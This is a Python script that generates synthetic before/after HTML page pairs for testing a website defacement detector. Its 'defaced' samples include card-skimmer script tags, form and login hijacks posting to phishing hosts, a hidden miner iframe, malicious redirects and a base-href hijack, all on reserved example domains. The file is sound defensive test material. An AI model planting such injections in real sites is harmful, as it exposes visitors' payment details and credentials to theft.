"""Generate the synthetic defacement corpus.

Run from backend/: python3 -I tests/fixtures/defacement/generate.py tests/fixtures/defacement

Every page is made up. Hosts use reserved example domains (RFC 2606/6761).
"""
import os, sys

OUT = sys.argv[1]

def page(title, body, head_extra="", lang="en"):
    return f"""<!doctype html>
<html lang="{lang}">
<head>
<meta charset="utf-8">
<title>{title}</title>
<link rel="stylesheet" href="/static/site.css">
{head_extra}</head>
<body>
{body}
</body>
</html>
"""

LOREM = [
    "Residents are reminded that the library will open late on Thursday while staff attend training.",
    "The new cycle path along the river is now complete and open to the public from dawn until dusk.",
    "Applications for community grants close at the end of the month; see the guidance notes for eligibility.",
    "Our customer service team is available Monday to Friday between nine and five, excluding public holidays.",
    "Free delivery applies to orders over fifty dollars within the metropolitan area.",
    "The committee met on Tuesday to discuss the draft budget and agreed to publish it for consultation.",
    "Road works on the high street are expected to finish two weeks ahead of schedule, weather permitting.",
    "Volunteers planted more than four hundred native trees at the wetlands reserve last weekend.",
    "Please check the product label for allergen information before ordering.",
    "Minutes from the previous meeting are available on request from the front desk.",
]

def para(i, n=3):
    return "\n".join(f"<p>{LOREM[(i + k) % len(LOREM)]}</p>" for k in range(n))

def council(name, extra="", news="", scripts="", footer_year="2026", title=None):
    nav = '<nav><a href="/">Home</a> <a href="/bins">Bins and recycling</a> <a href="/rates">Rates</a> <a href="/contact">Contact us</a></nav>'
    body = f"""<header><img src="/logo.svg" alt="{name}"><h1>{name}</h1></header>
{nav}
<main>
<h2>Latest news</h2>
{news or para(0)}
{extra}
<form action="/search" method="get"><input name="q" aria-label="Search"><button>Search</button></form>
</main>
<footer><p>&copy; {footer_year} {name}. All rights reserved.</p></footer>
<script src="/static/site.js"></script>
{scripts}"""
    return page(title or f"{name} | Home", body)

def shop(name, products, extra="", scripts="", title=None, form_action="/checkout"):
    items = "\n".join(f'<li class="product"><a href="/p/{i}">{p}</a> <span class="price">${price}</span></li>' for i, (p, price) in enumerate(products))
    body = f"""<header><h1>{name}</h1><a href="/cart">Cart (0)</a></header>
<main>
<h2>Featured products</h2>
<ul>{items}</ul>
{extra}
<form action="{form_action}" method="post"><input type="email" name="email" aria-label="Email"><button>Sign up</button></form>
</main>
<footer><p>{name} Pty Ltd</p></footer>
<script src="/static/shop.js"></script>
<script src="https://cdn.shopjs.example/v3/cart.js"></script>
{scripts}"""
    return page(title or f"{name} - Online store", body)

def news(name, headlines, extra="", scripts="", title=None, iframe=""):
    lis = "\n".join(f'<article><h3><a href="/story/{i}">{h}</a></h3><p>{LOREM[i % len(LOREM)]}</p></article>' for i, h in enumerate(headlines))
    body = f"""<header><h1>{name}</h1><time datetime="2026-12-01T08:00:00Z">1 December 2026</time></header>
<main>
{lis}
{iframe}
{extra}
</main>
<aside><h2>Most read</h2><ol><li>Weather warning for the weekend</li><li>Local team wins final</li></ol></aside>
<footer><p>{name} Media</p></footer>
<script>window.__STATE__ = {{"build": "a1b2c3", "ts": 1764576000}};</script>
<script src="https://analytics.metrics.example/tag.js" async></script>
{scripts}"""
    return page(title or f"{name} - News", body)

HEADLINES = [
    "Council approves new playground for Riverside Park",
    "Rainfall totals above average for November",
    "Library extends weekend opening hours",
    "Farmers market moves to the town square",
    "School holiday program announced",
    "Bridge repairs to begin in January",
]
PRODUCTS = [("Ceramic mug", "18.00"), ("Linen tea towel", "12.50"), ("Wool throw", "89.00"), ("Beeswax candle", "24.00")]

clean = {}
defaced = {}

# ---- Clean churn pairs (routine edits that should raise no signal) ----
c = "Shire of Example"
clean["council-news-item-added"] = (council(c), council(c, news=para(1) + "\n" + para(4, 1)))
clean["council-footer-year"] = (council(c, footer_year="2025"), council(c, footer_year="2026"))
clean["council-asset-version"] = (council(c), council(c).replace("/static/site.js", "/static/site.js?v=20261201").replace("site.css", "site.css?v=7"))
clean["council-paragraph-edit"] = (council(c), council(c, news=para(0).replace("Thursday", "Friday")))
clean["council-new-section"] = (council(c), council(c, extra="<section><h2>Events</h2><ul><li>Carols by candlelight, 20 December</li><li>Australia Day breakfast</li></ul></section>"))
clean["council-first-party-cdn"] = (council(c), council(c, scripts='<script src="https://static.shireofexample.example/js/map.js"></script>').replace("Shire of Example", "Shire of Example"))
clean["council-consent-banner"] = (council(c), council(c, extra='<div class="cookie-banner" role="dialog"><p>We use cookies to improve this site.</p><button>Accept</button></div>'))
clean["council-alert-banner"] = (council(c), council(c, extra='<div class="alert"><p>Fire danger rating today: High. Check conditions before you travel.</p></div>'))
clean["council-reordered-news"] = (council(c, news=para(0) + para(3)), council(c, news=para(3) + para(0)))
clean["council-search-form-unchanged-action"] = (council(c), council(c).replace('method="get"', 'method="get" class="search"'))
s = "Example Homewares"
clean["shop-price-change"] = (shop(s, PRODUCTS), shop(s, [(p, "15.00" if i == 0 else pr) for i, (p, pr) in enumerate(PRODUCTS)]))
clean["shop-product-added"] = (shop(s, PRODUCTS), shop(s, PRODUCTS + [("Jute basket", "35.00")]))
clean["shop-product-removed"] = (shop(s, PRODUCTS), shop(s, PRODUCTS[:3]))
clean["shop-sale-banner"] = (shop(s, PRODUCTS), shop(s, PRODUCTS, extra='<div class="banner"><h2>Summer sale</h2><p>Twenty percent off everything this weekend.</p></div>'))
clean["shop-title-unchanged-whitespace"] = (shop(s, PRODUCTS), shop(s, PRODUCTS, title=f"  {s} -   Online store "))
clean["shop-cdn-version"] = (shop(s, PRODUCTS), shop(s, PRODUCTS).replace("cdn.shopjs.example/v3/cart.js", "cdn.shopjs.example/v4/cart.min.js"))
clean["shop-inline-script-rewritten"] = (
    shop(s, PRODUCTS, scripts='<script>window.cart = {"items": 0, "nonce": "8f1c"};</script>'),
    shop(s, PRODUCTS, scripts='<script>window.cart = {"items": 2, "nonce": "77ab"};</script>'),
)
clean["shop-json-ld-added"] = (shop(s, PRODUCTS), shop(s, PRODUCTS, scripts='<script type="application/ld+json">{"@type": "Store", "name": "Example Homewares"}</script>'))
clean["shop-out-of-stock"] = (shop(s, PRODUCTS), shop(s, PRODUCTS).replace('<span class="price">$89.00</span>', '<span class="price">Sold out</span>'))
clean["shop-checkout-subdomain"] = (shop(s, PRODUCTS, form_action="/subscribe"), shop(s, PRODUCTS, form_action="https://www.examplehomewares.example/subscribe").replace("Example Homewares", "Example Homewares"))
n = "The Example Herald"
clean["news-headlines-rotate"] = (news(n, HEADLINES[:4]), news(n, HEADLINES[2:6]))
clean["news-timestamp-and-state"] = (news(n, HEADLINES[:4]), news(n, HEADLINES[:4]).replace("1 December 2026", "2 December 2026").replace('"ts": 1764576000', '"ts": 1764662400').replace("a1b2c3", "d4e5f6"))
clean["news-video-embed-same-host"] = (
    news(n, HEADLINES[:4], iframe='<iframe src="https://video.example/embed/abc" width="560" height="315" title="Video"></iframe>'),
    news(n, HEADLINES[:4], iframe='<iframe src="https://video.example/embed/xyz" width="560" height="315" title="Video"></iframe>'),
)
clean["news-breaking-banner"] = (news(n, HEADLINES[:4]), news(n, HEADLINES[:4], extra='<div class="breaking"><strong>Breaking:</strong> Storm warning issued for coastal areas.</div>'))
clean["news-title-same-case-change"] = (news(n, HEADLINES[:4], title="The Example Herald - News"), news(n, HEADLINES[:4], title="The Example Herald - NEWS"))
clean["news-story-about-hacking"] = (
    news(n, HEADLINES[:4], extra="<p>Police say a local business was hacked by a criminal group last year; an arrest was made in March.</p>"),
    news(n, HEADLINES[:4], extra="<p>Police say a local business was hacked by a criminal group last year; an arrest was made in March. The trial begins next week.</p>"),
)
clean["news-longer-page"] = (news(n, HEADLINES[:2]), news(n, HEADLINES))
clean["news-shorter-but-substantial"] = (news(n, HEADLINES), news(n, HEADLINES[:3]))
clean["news-comments-count"] = (news(n, HEADLINES[:4], extra="<p>12 comments</p>"), news(n, HEADLINES[:4], extra="<p>47 comments</p>"))
clean["news-analytics-attrs"] = (news(n, HEADLINES[:4]), news(n, HEADLINES[:4]).replace('tag.js" async', 'tag.js" async defer data-site="herald"'))
clean["blog-new-post"] = (
    page("Example Gardening Blog", "<main><h1>Example Gardening Blog</h1><article><h2>Pruning roses</h2>" + para(2) + "</article></main>"),
    page("Example Gardening Blog", "<main><h1>Example Gardening Blog</h1><article><h2>Summer mulching</h2>" + para(5) + "</article><article><h2>Pruning roses</h2>" + para(2) + "</article></main>"),
)
clean["blog-typo-fix"] = (
    page("About us", "<main><h1>About us</h1><p>We are a smal team of volunteers.</p>" + para(6) + "</main>"),
    page("About us", "<main><h1>About us</h1><p>We are a small team of volunteers.</p>" + para(6) + "</main>"),
)
clean["club-fixture-update"] = (
    page("Example Rovers FC", "<main><h1>Fixtures</h1><table><tr><td>Sat 6 Dec</td><td>Rovers v United</td><td>2pm</td></tr></table>" + para(7) + "</main>"),
    page("Example Rovers FC", "<main><h1>Fixtures</h1><table><tr><td>Sat 6 Dec</td><td>Rovers 2 - 1 United</td><td>FT</td></tr><tr><td>Sat 13 Dec</td><td>City v Rovers</td><td>3pm</td></tr></table>" + para(7) + "</main>"),
)
clean["clinic-hours-change"] = (
    page("Example Family Clinic", "<main><h1>Opening hours</h1><p>Monday to Friday 8am to 6pm.</p>" + para(3) + "</main>"),
    page("Example Family Clinic", "<main><h1>Opening hours</h1><p>Monday to Friday 8am to 6pm. Closed 25 and 26 December.</p>" + para(3) + "</main>"),
)
clean["uni-maps-embed-added"] = (
    page("Example University - Campus", "<main><h1>Campus map</h1>" + para(4) + "</main>"),
    page("Example University - Campus", "<main><h1>Campus map</h1>" + para(4) + '<iframe src="https://maps.example/embed?q=campus" width="600" height="400" title="Map"></iframe></main>'),
)

# ---- Defaced pairs (should raise at least one signal at high or above) ----
DEF_BODY = '<body style="background:#000;color:#0f0"><center><h1>Hacked by Gh0st Crew</h1><p>Your security is low. Greetz to all my friends.</p></center></body>'
def replaced(title, body):
    return f"<!doctype html><html><head><title>{title}</title></head>{body}</html>\n"

defaced["council-full-replace"] = (council(c), replaced("Hacked by Gh0st Crew", DEF_BODY))
defaced["shop-full-replace"] = (shop(s, PRODUCTS), replaced("Owned", '<body><h1>pwned by z3r0</h1><marquee>fix your security</marquee></body>'))
defaced["news-full-replace"] = (news(n, HEADLINES), replaced("HACKED", '<body><h1>h4cked by Sh4dow Team</h1><img src="https://img.defacer.example/flag.gif"></body>'))
defaced["council-skimmer-script"] = (council(c), council(c, scripts='<script src="https://cdn-analytics.skimmer.example/jquery.min.js"></script>'))
defaced["shop-payment-skimmer"] = (shop(s, PRODUCTS), shop(s, PRODUCTS, scripts='<script src="https://payments-cdn.evil.example/checkout.js"></script>'))
defaced["shop-form-hijack"] = (shop(s, PRODUCTS), shop(s, PRODUCTS, form_action="https://collect.phish.example/submit"))
defaced["council-login-phish"] = (
    council(c, extra='<form action="/login" method="post"><input name="user"><input type="password" name="pw"><button>Log in</button></form>'),
    council(c, extra='<form action="https://login-shireofexample.phish.example/" method="post"><input name="user"><input type="password" name="pw"><button>Log in</button></form>'),
)
defaced["news-hidden-miner-iframe"] = (news(n, HEADLINES), news(n, HEADLINES, iframe='<iframe src="https://coin.miner.example/w" width="1" height="1" style="display:none"></iframe>'))
defaced["council-redirect-inline"] = (council(c), council(c, scripts="<script>if(!document.cookie.includes('seen')){window.location='https://casino.spam.example/?r=council'}</script>"))
defaced["shop-seo-spam-and-script"] = (shop(s, PRODUCTS), shop(s, PRODUCTS, extra='<div style="display:none"><a href="https://pills.spam.example">cheap pills</a></div>', scripts='<script src="https://spam-cdn.example/inject.js"></script>'))
defaced["news-title-and-phrase"] = (news(n, HEADLINES), news(n, HEADLINES, title="Hacked by Anonymous", extra="<h2>We are Anonymous. We do not forgive. We do not forget.</h2>"))
defaced["council-phrase-injected"] = (council(c), council(c, extra='<div class="notice"><h2>Defaced by R00t Squad</h2><p>greetz: x, y, z</p></div>'))
defaced["blog-zero-width-phrase"] = (
    page("Example Gardening Blog", "<main><h1>Example Gardening Blog</h1>" + para(2) + "</main>"),
    page("Example Gardening Blog", "<main><h1>Ha\u200bcked b\u200by N1ght Owl</h1>" + para(2) + "</main>"),
)
defaced["clinic-gutted"] = (
    page("Example Family Clinic", "<main><h1>Opening hours</h1>" + para(0, 6) + "</main>"),
    page("Example Family Clinic", "<main><p>.</p></main>"),
)
defaced["uni-hackeado"] = (
    page("Example University", "<main><h1>Welcome</h1>" + para(1, 4) + "</main>"),
    page("Hackeado por Los Fantasmas", "<main><h1>Hackeado por Los Fantasmas</h1></main>"),
)
defaced["shop-base-href-hijack"] = (
    shop(s, PRODUCTS),
    shop(s, PRODUCTS).replace('<link rel="stylesheet"', '<base href="https://assets.hijack.example/"><link rel="stylesheet"'),
)
defaced["club-data-uri-script"] = (
    page("Example Rovers FC", "<main><h1>Fixtures</h1>" + para(7) + "</main>"),
    page("Example Rovers FC", "<main><h1>Fixtures</h1>" + para(7) + '<script src="data:text/javascript;base64,ZG9jdW1lbnQud3JpdGUoJ2hhY2tlZCcp"></script></main>'),
)

# v0.2 rules: redirects and structure.
defaced["uni-meta-refresh"] = (
    page("Example University", "<main><h1>Study with us</h1>" + para(2) + "</main>"),
    page("Example University", "<main><h1>Study with us</h1>" + para(2) + "</main>",
         head_extra='<meta http-equiv="refresh" content="0; url=https://pills.spam.example/uni">\n'),
)
clean["blog-meta-refresh-same-site"] = (
    page("Garden notes", "<main><h1>Moved</h1>" + para(5) + "</main>"),
    page("Garden notes", "<main><h1>Moved</h1>" + para(5) + "</main>",
         head_extra='<meta http-equiv="refresh" content="5; url=/2026/new-address">\n'),
)
clean["club-js-redirect-first-party"] = (
    page("Example Rovers FC", "<main><h1>Fixtures</h1>" + para(7) + "</main>"
         "<script>if (location.pathname === '/old') { location.href = '/fixtures'; }</script>"),
    page("Example Rovers FC", "<main><h1>Fixtures</h1>" + para(7) + "</main>"
         "<script>if (location.pathname === '/old') { location.href = 'https://shop.rovers.example/'; }</script>"),
)
clean["news-section-redesign"] = (
    news("The Example Herald", HEADLINES),
    news("The Example Herald", HEADLINES,
         extra="<section class=\"newsletter\"><h2>Get the morning briefing</h2><form action=\"/subscribe\" method=\"post\"><label>Email <input type=\"email\" name=\"email\"></label><button>Subscribe</button></form></section>"),
)

SITES = {
    "council": "https://www.shireofexample.example/",
    "shop": "https://www.examplehomewares.example/",
    "news": "https://www.exampleherald.example/",
    "blog": "https://blog.gardening.example/",
    "club": "https://www.rovers.example/",
    "clinic": "https://www.clinic.example/",
    "uni": "https://www.university.example/",
}

for kind, pairs in (("clean", clean), ("defaced", defaced)):
    for name, (before, after) in pairs.items():
        d = os.path.join(OUT, kind, name)
        os.makedirs(d, exist_ok=True)
        open(os.path.join(d, "url.txt"), "w").write(SITES[name.split("-")[0]] + "\n")
        open(os.path.join(d, "before.html"), "w").write(before)
        open(os.path.join(d, "after.html"), "w").write(after)
print(len(clean), "clean", len(defaced), "defaced")
